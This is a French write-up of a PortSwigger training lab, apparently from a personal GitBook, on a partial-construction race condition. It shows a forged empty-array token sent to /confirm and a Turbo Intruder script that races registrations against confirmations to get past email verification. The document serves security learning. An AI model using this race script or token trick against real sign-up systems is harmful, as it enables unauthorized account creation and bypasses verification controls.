---
icon: stopwatch
---

# Race condition en construction partielle

### Partial construction race conditions

{% embed url="https://portswigger.net/web-security/race-conditions/lab-race-conditions-partial-construction" %}

#### Objectif du lab

* Le site propose un mécanisme d’inscription avec **vérification d’email**.
* Une **condition de course** permet de **bypasser la vérification** et de s’inscrire avec une adresse arbitraire.
* But final : **créer un compte**, se connecter, puis **supprimer l’utilisateur `carlos`**.

#### Contexte observé (inscription)

* Message côté UI : _“If you work for GinAndJuice, please use your @ginandjuice.shop email address”_.

<figure><img src="../../.gitbook/assets/{A18E1907-6B04-4C77-949C-F8B12AF0A421}.png" alt=""><figcaption></figcaption></figure>

Tentative de création de compte avec l’email fourni par le lab → réponse **“invalid email address”**.

<figure><img src="../../.gitbook/assets/{E5DDCCA7-1BEF-42AE-8C8A-8DC3AF55C4BB}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{5D9701C9-ECBC-476D-9AD8-D38EC2CA4DAF}.png" alt=""><figcaption></figcaption></figure>

Tentative avec un email conforme, ex. `jordan@ginandjuice.shop` → réponse :

**“Please check your emails for your account registration link”**.

{% code overflow="wrap" %}
```bash
csrf=HggS13aIQlQSXW9Tdhh1NmOGrSYIalTN&username=wiener&email=wiener%40exploit-0ad00064047bcce1804a250e017f00f9.exploit-server.net&password=peter
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{7B94D162-1DED-46B2-B278-970DFAD645FE}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{A2F88AE9-8978-4E93-85CB-A6DF3687B997}.png" alt=""><figcaption></figcaption></figure>

#### Analyse du fonctionnement (resources/users.js)

<figure><img src="../../.gitbook/assets/{61020D38-C14D-475A-9587-0A93364AA401}.png" alt=""><figcaption></figcaption></figure>

Dans `users.js`, on voit :

* Le formulaire de register envoie `username`, `email`, `password`.
* La confirmation d’email est réalisée via un **POST** vers :
  * `POST /confirm?token=...`
* Le token est extrait de l’URL et injecté dans l’action du form de confirmation.

Conclusion : la validation dépend d’un endpoint **/confirm** avec un **token** transmis en query string.

```javascript
const createRegistrationForm = () => {
    const form = document.getElementById('user-registration');

    const usernameLabel = document.createElement('label');
    usernameLabel.textContent = 'Username';
    const usernameInput = document.createElement('input');
    usernameInput.required = true;
    usernameInput.type = 'text';
    usernameInput.name = 'username';

    const emailLabel = document.createElement('label');
    emailLabel.textContent = 'Email';
    const emailInput = document.createElement('input');
    emailInput.required = true;
    emailInput.type = 'email';
    emailInput.name = 'email';

    const passwordLabel = document.createElement('label');
    passwordLabel.textContent = 'Password';
    const passwordInput = document.createElement('input');
    passwordInput.required = true;
    passwordInput.type = 'password';
    passwordInput.name = 'password';

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Register';

    form.appendChild(usernameLabel);
    form.appendChild(usernameInput);
    form.appendChild(emailLabel);
    form.appendChild(emailInput);
    form.appendChild(passwordLabel);
    form.appendChild(passwordInput);
    form.appendChild(button);
}

const confirmEmail = () => {
    const container = document.getElementsByClassName('confirmation')[0];

    const parts = window.location.href.split("?");
    const query = parts.length == 2 ? parts[1] : "";
    const action = query.includes('token') ? query : "";

    const form = document.createElement('form');
    form.method = 'POST';
    form.action = '/confirm?' + action;

    const button = document.createElement('button');
    button.className = 'button';
    button.type = 'submit';
    button.textContent = 'Confirm';

    form.appendChild(button);
    container.appendChild(form);
}
```

#### Première piste et blocage

* Tentative de forcer une confirmation vide :

```http
POST /confirm?token=token
```

<figure><img src="../../.gitbook/assets/{C969BCB1-E99A-4D2C-B948-62599AA6EFFB}.png" alt=""><figcaption></figcaption></figure>

* Réponse : **Forbidden** → endpoint protégé contre token vide “classique”.

<figure><img src="../../.gitbook/assets/{17D6D042-46C7-435C-9442-D9FC5D60E1ED}.png" alt=""><figcaption></figcaption></figure>

#### Contournement de la protection (interprétation alternative)

{% embed url="https://portswigger.net/web-security/race-conditions#partial-construction-race-conditions" %}

Nouvelle tentative :

```bash
/confirm?token[]=
```

* Réponse : **“Incorrect token: Array”**
  * Interprétation : le backend ne bloque plus “comme Forbidden”, il **traite** la valeur (mais signale qu’elle est un tableau).

<figure><img src="../../.gitbook/assets/{AF2023A8-A80E-46D2-A9FA-CBBFEBF17CED}.png" alt=""><figcaption></figcaption></figure>

#### Observation des timings

* La requête **register** est plus lente :
* \~ **199 ms**

La requête **confirm** est plus rapide :

* \~ **78 ms**

<figure><img src="../../.gitbook/assets/{289847AD-FA12-4C23-A653-682E363F7785}.png" alt=""><figcaption></figcaption></figure>

Idée : **bombarder** `/confirm?token[]=` pendant la fenêtre où le compte est en cours de création, pour déclencher une confirmation “au mauvais moment”.

### Exploitation

#### Méthode 1 — Intruder “classique” (concurrence)

1. Envoyer la requête `POST /confirm?token[]=` dans Intruder.

<figure><img src="../../.gitbook/assets/{C4110C95-5EF1-4F6E-B08E-E6C940F4DA91}.png" alt=""><figcaption></figcaption></figure>

* Configurer l’envoi en **requêtes concurrentes** (ex. 10).

<figure><img src="../../.gitbook/assets/{9DC02AFB-6CFC-4C98-8F2B-70938D7E15AB}.png" alt=""><figcaption></figcaption></figure>

* Pendant ce spam, depuis Repeater (ou navigateur), créer plusieurs comptes :
  * `test1`, `test2`, `test3`, … `test7`

Vérifier les réponses d’Intruder :

* Une des réponses finit par retourner **200**

<figure><img src="../../.gitbook/assets/{6E3F2E7D-5D33-45FC-89DF-9B1CDF3BD983}.png" alt=""><figcaption></figcaption></figure>

Essayer de se connecter avec les comptes test :

* Succès observé (ex. `test2`).

<figure><img src="../../.gitbook/assets/{7EEA86E1-3FDD-4EFE-A8F5-7DA2B800B52A}.png" alt=""><figcaption></figcaption></figure>

#### Méthode 2 — Turbo Intruder (Race single packet attack)

1. Sélectionner une requête et l’envoyer à **Turbo Intruder**.

<figure><img src="../../.gitbook/assets/{95A1879D-38AA-4B41-B114-10CD3B29CA3F}.png" alt=""><figcaption></figcaption></figure>

* Choisir l’attaque **race / single packet**.

<figure><img src="../../.gitbook/assets/{54164CBD-FEB5-4DF7-A0BC-A0DC3AD2C510}.png" alt=""><figcaption></figcaption></figure>

Utiliser ce script :

Principe du script (tel qu’appliqué ici) :

* Mettre en file **plusieurs registrations** (usernames `lol0..lol19`)
* Mettre en file **beaucoup de confirmations** (`/confirm?token[]=`)
* Ouvrir la “gate” pour déclencher la condition de course.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )

    confirmation_email = '''POST /confirm?token[]= HTTP/2
Host: 0a0700db04dacc3080b6262500af004e.web-security-academy.net
Cookie: phpsessionid=sOwKShdkHig4oxnUpwlWZ82vFl6rwdom
Content-Length: 0

'''

    gate_name = "race1"

    for i in range(20):
        username = "lol" + str(i)
        engine.queue(target.req, [username], gate=gate_name)

    for j in range(50):
        engine.queue(confirmation_email, [], gate=gate_name)

    engine.openGate(gate_name)


def handleResponse(req, interesting):
    table.add(req)
```

<figure><img src="../../.gitbook/assets/{74D37D79-9A46-4D52-8BE7-CCBBD605E6C4}.png" alt=""><figcaption></figcaption></figure>

#### Résultat attendu

* Au moins un compte est créé **comme si l’email était confirmé** (sans posséder le token).
* On peut alors se connecter avec ce compte, puis utiliser les fonctionnalités du compte pour atteindre l’objectif du lab (suppression de `carlos`).

<figure><img src="../../.gitbook/assets/{DD4E6F03-47AB-4F9D-9D1B-18FAF8A83924}.png" alt=""><figcaption></figcaption></figure>
